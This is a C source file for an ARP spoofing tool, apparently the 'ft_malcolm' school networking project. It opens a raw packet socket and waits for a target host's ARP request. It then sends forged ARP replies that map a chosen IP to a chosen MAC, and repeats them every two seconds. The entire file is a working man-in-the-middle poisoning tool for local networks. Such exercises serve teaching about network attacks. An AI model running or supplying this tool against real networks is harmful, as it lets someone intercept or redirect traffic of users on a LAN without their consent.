#include "ft_malcolm.h"
#include "libft.h"

#define COLOR_ANSI_RED		"\033[31m"
#define COLOR_ANSI_RESET	"\033[0m"

static volatile sig_atomic_t g_running = 1;

static void	on_signal(int signal_number)
{
	(void)signal_number;
	g_running = 0;
}

static int	fail(const char *message, char *arg1)
{
	const char *fmt = COLOR_ANSI_RED "ERROR" COLOR_ANSI_RESET ": ";
	fprintf(stderr, fmt);
	fprintf(stderr, message, arg1?arg1:"");
	fprintf(stderr, "\n");
	return 1;
}

static int	find_interface(struct in_addr source, struct in_addr target, char name[IFNAMSIZ], unsigned int *index)
{
	struct ifaddrs	*all;
	struct ifaddrs	*it;
	struct in_addr	address;
	struct in_addr	mask;
	int				found;

	if (getifaddrs(&all) < 0)
		return (0);
	
	found = 0;
	it = all;
	while (it)
	{
		if (it->ifa_addr && it->ifa_netmask && it->ifa_addr->sa_family == AF_INET && !(it->ifa_flags & IFF_LOOPBACK))
		{
			address = ((struct sockaddr_in *)it->ifa_addr)->sin_addr;
			mask = ((struct sockaddr_in *)it->ifa_netmask)->sin_addr;
			if ((source.s_addr & mask.s_addr) == (address.s_addr & mask.s_addr) && (target.s_addr & mask.s_addr) == (address.s_addr & mask.s_addr))
			{
				if (ft_strlen(it->ifa_name) < IFNAMSIZ)
				{
					ft_strlcpy(name, it->ifa_name, IFNAMSIZ);
					*index = if_nametoindex(name);
					if (*index)
						found = 1;
				}
				break;
			}
		}
		it = it->ifa_next;
	}
	freeifaddrs(all);
	return (found);
}

static int	is_request_for_target(const arp_frame *frame, struct in_addr source, struct in_addr target)
{
	if (ntohs(frame->eth.ether_type) != ETHERTYPE_ARP
		|| ntohs(frame->arp.arp_hrd) != ARPHRD_ETHER
		|| ntohs(frame->arp.arp_pro) != ETHERTYPE_IP
		|| frame->arp.arp_hln != 6 || frame->arp.arp_pln != 4
		|| ntohs(frame->arp.arp_op) != ARPOP_REQUEST)
		return 0;
	
	if (ft_memcmp(frame->arp.arp_tpa, &source.s_addr, 4) != 0 || ft_memcmp(frame->arp.arp_spa, &target.s_addr, 4) != 0)
		return 0;
	return 1;
}

static int	is_target_request(const arp_frame *frame, struct in_addr source, struct in_addr target, const uint8_t target_mac[6])
{
	return (is_request_for_target(frame, source, target)
		&& ft_memcmp(frame->arp.arp_sha, target_mac, 6) == 0
		&& ft_memcmp(frame->eth.ether_shost, target_mac, 6) == 0);
}

static void	report_target_mac_mismatch(const arp_frame *frame, const char *expected_mac)
{
	fprintf(stderr, "ft_malcolm: target MAC mismatch: expected %s, ", expected_mac);
	fprintf(stderr, "ARP sender is %02x:%02x:%02x:%02x:%02x:%02x, ",
		(unsigned int)frame->arp.arp_sha[0], (unsigned int)frame->arp.arp_sha[1],
		(unsigned int)frame->arp.arp_sha[2], (unsigned int)frame->arp.arp_sha[3],
		(unsigned int)frame->arp.arp_sha[4], (unsigned int)frame->arp.arp_sha[5]);
	fprintf(stderr, "Ethernet source is %02x:%02x:%02x:%02x:%02x:%02x\n",
		(unsigned int)frame->eth.ether_shost[0], (unsigned int)frame->eth.ether_shost[1],
		(unsigned int)frame->eth.ether_shost[2], (unsigned int)frame->eth.ether_shost[3],
		(unsigned int)frame->eth.ether_shost[4], (unsigned int)frame->eth.ether_shost[5]);
}

static int	send_reply(int fd, unsigned int ifindex, const arp_frame *request, struct in_addr source, const uint8_t source_mac[6])
{
	arp_frame				reply;
	struct sockaddr_ll		destination;

	ft_memset(&reply, 0, sizeof(reply));
	ft_memcpy(reply.eth.ether_dhost, request->eth.ether_shost, 6);
	ft_memcpy(reply.eth.ether_shost, source_mac, 6);
	
	reply.eth.ether_type = htons(ETHERTYPE_ARP);
	reply.arp.arp_hrd = htons(ARPHRD_ETHER);
	reply.arp.arp_pro = htons(ETHERTYPE_IP);
	reply.arp.arp_hln = 6;
	reply.arp.arp_pln = 4;
	reply.arp.arp_op = htons(ARPOP_REPLY);
	
	ft_memcpy(reply.arp.arp_sha, source_mac, 6);
	ft_memcpy(&reply.arp.arp_spa, &source.s_addr, 4);
	ft_memcpy(reply.arp.arp_tha, request->arp.arp_sha, 6);
	ft_memcpy(&reply.arp.arp_tpa, &request->arp.arp_spa, 4);
	ft_memset(&destination, 0, sizeof(destination));
	
	destination.sll_family = AF_PACKET;
	destination.sll_protocol = htons(ETH_P_ARP);
	destination.sll_ifindex = (int)ifindex;
	destination.sll_halen = 6;
	ft_memcpy(destination.sll_addr, request->eth.ether_shost, 6);
	
	if (sendto(fd, &reply, sizeof(reply), 0, (struct sockaddr *)&destination, sizeof(destination)) < 0)
		return 0;
	
	return 1;
}

int	main(int argc, char **argv)
{
	struct in_addr		source;
	struct in_addr		target;
	uint8_t				source_mac[6];
	uint8_t				target_mac[6];
	char				interface[IFNAMSIZ];
	unsigned int		ifindex;
	struct sigaction	action;
	struct sockaddr_ll	from;
	socklen_t			from_len;
	arp_frame			frame;
	ssize_t				size;
	int					fd;

	if (argc != 5)
		return fail("Usage: %s source_ip source_mac target_ip target_mac", argv[0]);
	
	// parse and load ips and macs
	if (inet_pton(AF_INET, argv[1], &source) != 1)
		return fail("Unknown host or invalid IP address: (%s).", argv[1]);
	if (!parse_mac(argv[2], source_mac))
		return fail("Invalid mac address: (%s)", argv[2]);
	if (inet_pton(AF_INET, argv[3], &target) != 1)
		return fail("Unknown host or invalid IP address: (%s).", argv[3]);
	if (!parse_mac(argv[4], target_mac))
		return fail("Invalid mac address: (%s)", argv[4]);

	// check root
	if (getuid() != 0)
		return fail("must be run as root to capture and send ARP packets", 0);
	
	if (!find_interface(source, target, interface, &ifindex))
		return fail("no available interface found for the source and target addresses", 0);
	
	printf("Found available interface: %s\n", interface);
	fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
	if (fd < 0)
		return fail("Socket: %s", strerror(errno));

	
	ft_memset(&action, 0, sizeof(action));
	
	// detect ctrlc
	action.sa_handler = on_signal;

	sigemptyset(&action.sa_mask);
	if (sigaction(SIGINT, &action, NULL) < 0)
	{
		close(fd);
		return fail("Sigaction: %s", strerror(errno));	
	}

	while (g_running)
	{
		from_len = sizeof(from);
		size = recvfrom(fd, &frame, sizeof(frame), 0, (struct sockaddr *)&from, &from_len);
		if (size < 0)
		{
			if (errno == EINTR && !g_running)
				break;
			if (errno == EINTR)
				continue;
			
			close(fd);
			return fail("Recvfrom: %s", strerror(errno));
		}

		if ((size_t)size < sizeof(frame) || from.sll_ifindex != (int)ifindex)
			continue;
		
		if (!is_target_request(&frame, source, target, target_mac))
		{
			if (is_request_for_target(&frame, source, target))
				report_target_mac_mismatch(&frame, argv[4]);
			
			continue;
		}

		printf("An ARP request has been broadcast.\n");
		printf("mac address of request: %s\n", argv[4]);
		printf("Now sending an ARP reply to the target address with spoofed source, please wait...\n");
		if (!send_reply(fd, ifindex, &frame, source, source_mac))
		{
			close(fd);
			return fail("Sendto: %s", strerror(errno));
		}

		printf("\nSent an ARP reply. Repeating every 2 seconds until Ctrl+C.\n");
		while (g_running)
		{
			sleep(2);
			if (!g_running)
				break;
			
			if (!send_reply(fd, ifindex, &frame, source, source_mac))
			{
				close(fd);
				return fail("Sendto: %s", strerror(errno));
			}
			printf("Sent another ARP reply.\n");
		}
		break;
	}
	
	close(fd);
	printf("Exiting program...\n");
	return 0;
}
